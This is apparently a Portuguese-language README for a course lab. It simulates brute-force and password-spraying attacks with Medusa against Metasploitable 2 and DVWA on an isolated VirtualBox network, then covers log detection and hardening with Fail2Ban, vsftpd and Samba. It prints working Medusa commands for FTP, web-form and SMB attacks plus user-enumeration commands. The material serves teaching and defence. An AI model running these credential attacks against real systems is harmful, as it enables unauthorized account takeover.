# Simulação de Ataques de Força Bruta com Kali Linux e Medusa (FTP, DVWA e SMB)

Projeto prático desenvolvido para o desafio da **DIO (Digital Innovation One)** com foco em segurança ofensiva controlada (Red Team) e medidas de prevenção/hardening (Blue Team), utilizando **Kali Linux**, **Medusa**, **Metasploitable 2** e **DVWA** em rede isolada no VirtualBox.

> [!WARNING]
> **Aviso Ético e Legal:** Todo o conteúdo, scripts e wordlists deste repositório têm finalidade exclusivamente educacional e devem ser executados **apenas em ambientes de laboratório isolados e autorizados** (como máquinas virtuais locais em rede Host-Only). O uso dessas técnicas contra sistemas de terceiros sem autorização explícita é ilegal.

---

## Sumário

- [Objetivos de Aprendizagem](#objetivos-de-aprendizagem)
- [Arquitetura do Laboratório](#arquitetura-do-laboratório)
- [Estrutura do Repositório](#estrutura-do-repositório)
- [1. Configuração do Ambiente e Reconhecimento](#1-configuração-do-ambiente-e-reconhecimento)
- [2. Cenário 1 — Força Bruta em FTP](#2-cenário-1--força-bruta-em-ftp)
- [3. Cenário 2 — Automação em Formulário Web (DVWA)](#3-cenário-2--automação-em-formulário-web-dvwa)
- [4. Cenário 3 — Password Spraying em SMB com Enumeração](#4-cenário-3--password-spraying-em-smb-com-enumeração)
- [5. Análise de Logs e Detecção (Blue Team)](#5-análise-de-logs-e-detecção-blue-team)
- [6. Medidas de Mitigação e Hardening](#6-medidas-de-mitigação-e-hardening)
- [Referências](#referências)

---

## Objetivos de Aprendizagem

- Compreender a mecânica de ataques de força bruta (*brute force*) e *password spraying* em serviços distintos (FTP, HTTP/Web e SMB).
- Configurar um laboratório isolado no VirtualBox utilizando rede **Host-Only**.
- Utilizar ferramentas de reconhecimento (`nmap`, `enum4linux`, `rpcclient`) e auditoria de credenciais (`medusa`) no Kali Linux.
- Validar acessos obtidos de forma controlada e analisar os rastros deixados em logs.
- Propor e configurar controles práticos de mitigação (`Fail2Ban`, *hardening* de `vsftpd`, Samba e proteção contra automação web).

---

## Arquitetura do Laboratório

O ambiente é composto por duas máquinas virtuais no **VirtualBox** conectadas a uma rede **Host-Only** (`vboxnet0`, faixa `192.168.56.0/24`), garantindo isolamento total da internet e da rede local do host.

```mermaid
flowchart LR
    KALI["Kali Linux (Atacante)<br/>IP: 192.168.56.102<br/>Ferramentas: Nmap, Medusa, enum4linux"]
    NET(("Rede VirtualBox<br/>Host-Only<br/>192.168.56.0/24"))
    META["Metasploitable 2 + DVWA (Alvo)<br/>IP: 192.168.56.101<br/>Portas: 21 (FTP), 80 (HTTP), 139/445 (SMB)"]

    KALI --- NET --- META
```

| Componente | Função | Sistema / Versão | Endereço IP (Exemplo) |
| :--- | :--- | :--- | :--- |
| **VM Atacante** | Enumeração e execução do Medusa | Kali Linux | `192.168.56.102` |
| **VM Alvo** | Serviços vulneráveis (FTP, DVWA, SMB) | Metasploitable 2 | `192.168.56.101` |
| **Adaptador de Rede** | Comunicação isolada entre VMs | VirtualBox Host-Only | `192.168.56.0/24` |

---

## Estrutura do Repositório

```text
projeto-dio/
├── README.md                         # Documentação completa do laboratório
├── LICENSE                           # Licença MIT
├── .gitignore                        # Arquivos temporários e logs ignorados
├── wordlists/
│   ├── users.txt                     # Lista de usuários comuns/padrão de lab
│   ├── passwords.txt                 # Lista de senhas fracas para brute force
│   └── spray_passwords.txt           # Lista reduzida para password spraying
├── scripts/
│   ├── recon_lab.sh                  # Reconhecimento inicial (Nmap + enum4linux)
│   └── run_medusa_scenarios.sh       # Automação dos cenários com Medusa
├── mitigation/
│   ├── jail.local.example            # Regras do Fail2Ban (FTP, Apache, SSH)
│   ├── vsftpd_hardening.conf         # Hardening para servidor FTP (vsftpd)
│   └── smb_hardening.conf            # Hardening para Samba (SMB)
└── images/
    └── README.md                     # Guia de organização das capturas de tela
```

---

## 1. Configuração do Ambiente e Reconhecimento

### 1.1. Configurando a Rede Host-Only no VirtualBox

1. No VirtualBox, acesse **Arquivo > Ferramentas > Gerenciador de Rede Hospedeira** e garanta que a interface `vboxnet0` esteja ativa com DHCP habilitado (ex.: `192.168.56.1/24`).
2. Nas configurações de rede das duas VMs (**Kali Linux** e **Metasploitable 2**), defina o **Adaptador 1** como **Placa exclusiva de hospedeiro (Host-Only Adapter)** apontando para `vboxnet0`.
3. Inicie ambas as VMs, verifique os IPs com `ip a` (ou `ifconfig`) e valide a conectividade com `ping`:

```bash
ping -c 3 192.168.56.101
```

### 1.2. Reconhecimento de Serviços

Antes de testar credenciais, identificamos quais portas estão abertas e quais versões de serviço estão em execução. Você pode rodar diretamente o script [`scripts/recon_lab.sh`](scripts/recon_lab.sh) ou executar os comandos manualmente:

```bash
chmod +x scripts/recon_lab.sh
./scripts/recon_lab.sh 192.168.56.101
```

Comando `nmap` equivalente:

```bash
nmap -sV -sC -p 21,80,139,445 192.168.56.101
```

Saída esperada dos serviços-alvo no Metasploitable 2:
- `21/tcp`: `vsftpd 2.3.4` (FTP)
- `80/tcp`: `Apache httpd 2.2.8` (hospedando o **DVWA** em `/dvwa`)
- `139/tcp` e `445/tcp`: `Samba smbd 3.X - 4.X` (SMB)

---

## 2. Cenário 1 — Força Bruta em FTP

O protocolo **FTP** (porta `21/tcp`) transmite credenciais em texto claro por padrão e, quando configurado sem limite de tentativas, permite testar combinações de usuário e senha rapidamente.

### 2.1. Execução com Medusa

Utilizando as wordlists [`wordlists/users.txt`](wordlists/users.txt) e [`wordlists/passwords.txt`](wordlists/passwords.txt):

```bash
medusa -h 192.168.56.101 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4 -f -v 4
```

**Parâmetros utilizados:**
- `-h 192.168.56.101`: IP do host alvo.
- `-U` / `-P`: caminhos das wordlists de usuários e senhas.
- `-M ftp`: módulo FTP do Medusa.
- `-t 4`: 4 threads simultâneas para acelerar o teste sem sobrecarregar a VM.
- `-f`: interrompe a execução assim que a primeira credencial válida for encontrada (remova `-f` para enumerar todas).
- `-v 4`: nível de verbosidade para acompanhar as tentativas.

### 2.2. Validação de Acesso

Após o Medusa retornar `ACCOUNT FOUND` (por exemplo, `msfadmin:msfadmin` ou `user:user`), validamos o acesso manualmente com o cliente `ftp`:

```bash
ftp 192.168.56.101
# Informar usuário e senha encontrados
# Executar 'pwd' e 'ls' para confirmar acesso ao diretório
```

---

## 3. Cenário 2 — Automação em Formulário Web (DVWA)

O **DVWA (Damn Vulnerable Web Application)** disponibiliza cenários de autenticação vulnerável em formulários HTTP. Podemos testar tanto a tela principal de login (`/dvwa/login.php`) quanto o módulo dedicado de *Brute Force* (`/dvwa/vulnerabilities/brute/`).

### 3.1. Ataque ao Formulário de Login (`POST`)

```bash
medusa -h 192.168.56.101 \
  -U wordlists/users.txt \
  -P wordlists/passwords.txt \
  -M web-form \
  -m FORM:"/dvwa/login.php" \
  -m DENY-SIGNAL:"Login failed" \
  -m FORM-DATA:"post?username=&password=&Login=Login" \
  -t 4 -f -v 4
```

### 3.2. Ataque ao Módulo Brute Force do DVWA (`GET` + Cookie de Sessão)

Quando o objetivo é testar o laboratório interno `/dvwa/vulnerabilities/brute/` com nível de segurança **Low**:

1. Faça login no DVWA pelo navegador (`admin` / `password`).
2. Em **DVWA Security**, configure o nível como `Low`.
3. Copie o valor do cookie `PHPSESSID` nas ferramentas de desenvolvedor do navegador (`F12 > Application/Storage > Cookies`).
4. Execute o Medusa passando o cookie via `CUSTOM-HEADER`:

```bash
medusa -h 192.168.56.101 \
  -U wordlists/users.txt \
  -P wordlists/passwords.txt \
  -M web-form \
  -m FORM:"/dvwa/vulnerabilities/brute/" \
  -m DENY-SIGNAL:"Username and/or password incorrect" \
  -m FORM-DATA:"get?username=&password=&Login=Login" \
  -m CUSTOM-HEADER:"Cookie: PHPSESSID=SEU_PHPSESSID_AQUI; security=low" \
  -t 4 -f -v 4
```

> [!NOTE]
> **Por que isso muda nos níveis Medium e High do DVWA?**
> No nível **Medium**, há um atraso artificial (`sleep(2)`) nas respostas de erro para desacelerar a automação. No nível **High**, o formulário passa a exigir um **token anti-CSRF (`user_token`)** único por requisição, inviabilizando o uso direto do módulo `web-form` padrão do Medusa sem extração prévia do token.

---

## 4. Cenário 3 — Password Spraying em SMB com Enumeração

Diferente do *brute force* tradicional (várias senhas para um usuário), o **Password Spraying** testa **uma única senha comum contra muitos usuários** por vez, reduzindo drasticamente o risco de acionar bloqueios de conta (*account lockout*).

### 4.1. Enumeração de Usuários SMB

Antes do spraying, enumeramos usuários válidos expostos pelo serviço Samba/SMB:

```bash
# Via Nmap NSE
nmap --script smb-enum-users -p 139,445 192.168.56.101

# Via enum4linux
enum4linux -U 192.168.56.101

# Via rpcclient (sessão nula / anônima, quando permitida)
rpcclient -U "" -N 192.168.56.101 -c "enumdomusers"
```

### 4.2. Execução do Password Spraying com Medusa (`smbnt`)

Com a lista de usuários consolidada em `wordlists/users.txt`, testamos uma senha por vez usando `-p` (minúsculo):

```bash
medusa -h 192.168.56.101 -U wordlists/users.txt -p "msfadmin" -M smbnt -t 2 -v 4
```

Para automatizar múltiplas rodadas com intervalo entre senhas usando [`wordlists/spray_passwords.txt`](wordlists/spray_passwords.txt), utilize o script [`scripts/run_medusa_scenarios.sh`](scripts/run_medusa_scenarios.sh):

```bash
chmod +x scripts/run_medusa_scenarios.sh
./scripts/run_medusa_scenarios.sh 192.168.56.101 smb-spray
```

### 4.3. Validação de Acesso SMB

Confirmamos as credenciais descobertas listando os compartilhamentos disponíveis com `smbclient`:

```bash
smbclient -L //192.168.56.101 -U msfadmin
```

---

## 5. Análise de Logs e Detecção (Blue Team)

Em um ambiente monitorado, ataques de força bruta e *password spraying* geram padrões claros nos logs dos serviços:

| Serviço | Arquivo de Log (Linux) | Indicador de Ataque |
| :--- | :--- | :--- |
| **FTP (`vsftpd`)** | `/var/log/vsftpd.log` e `/var/log/auth.log` | Alta frequência de `FAIL LOGIN` vindos do mesmo IP em segundos. |
| **Web (`Apache/DVWA`)** | `/var/log/apache2/access.log` | Centenas de requisições `POST /dvwa/login.php` ou `GET /dvwa/vulnerabilities/brute/` com `User-Agent` automatizado ou padrão repetitivo. |
| **SMB (`Samba`)** | `/var/log/samba/log.<ip>` | Sequência de falhas `NT_STATUS_LOGON_FAILURE` para múltiplos usuários distintos no mesmo intervalo (assinatura típica de *spraying*). |

---

## 6. Medidas de Mitigação e Hardening

Abaixo estão as contramedidas recomendadas para cada vetor explorado. Exemplos prontos de configuração estão disponíveis na pasta [`mitigation/`](mitigation/).

### 6.1. Proteção Transversal (Bloqueio por IP e Políticas de Acesso)

- **Fail2Ban:** Monitora logs em tempo real e bloqueia temporariamente IPs que excedem o limite de falhas de login. Veja o modelo em [`mitigation/jail.local.example`](mitigation/jail.local.example).
- **Política de Senhas Fortes + MFA:** Exigir senhas longas (passphrases), proibir senhas padrão de instalação e aplicar Autenticação Multifator (MFA) sempre que suportado.
- **Princípio do Menor Privilégio:** Desabilitar contas padrão/não utilizadas (`guest`, `service`, `test`) e segmentar serviços administrativos em VLANs ou VPNs.

### 6.2. Hardening Específico por Serviço

- **FTP (`vsftpd`):**
  - Substituir FTP por **SFTP** (sobre SSH) ou FTPS para evitar credenciais em texto claro.
  - Desabilitar login anônimo (`anonymous_enable=NO`), restringir usuários autorizados (`userlist_enable=YES`) e limitar conexões por IP (`max_per_ip=3`). Modelo em [`mitigation/vsftpd_hardening.conf`](mitigation/vsftpd_hardening.conf).
- **Aplicações Web (DVWA / Login HTTP):**
  - Implementar **Rate Limiting** (ex.: `mod_evasive`, NGINX `limit_req` ou WAF) por IP e por conta.
  - Exigir **tokens anti-CSRF** aleatórios por requisição e **CAPTCHA** após *N* tentativas inválidas.
  - Aplicar *account lockout* progressivo (*exponential backoff*) sem vazar se o usuário existe ou não (mensagens genéricas).
- **SMB (`Samba`):**
  - Desabilitar **SMBv1** (`server min protocol = SMB2_10`) e exigir assinatura de pacotes (`server signing = mandatory`).
  - Bloquear enumeração anônima de usuários e compartilhamentos (`restrict anonymous = 2`). Modelo em [`mitigation/smb_hardening.conf`](mitigation/smb_hardening.conf).
  - Restringir portas `139` e `445` via firewall apenas às sub-redes internas estritamente necessárias.

---

## Referências

- [Kali Linux – Site Oficial](https://www.kali.org/)
- [Medusa – Documentação Oficial](http://www.foofus.net/jmk/medusa/medusa.html)
- [Nmap – Manual Oficial](https://nmap.org/book/)
- [DVWA – Damn Vulnerable Web Application](http://www.dvwa.co.uk/)
- [OWASP Authentication Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html)
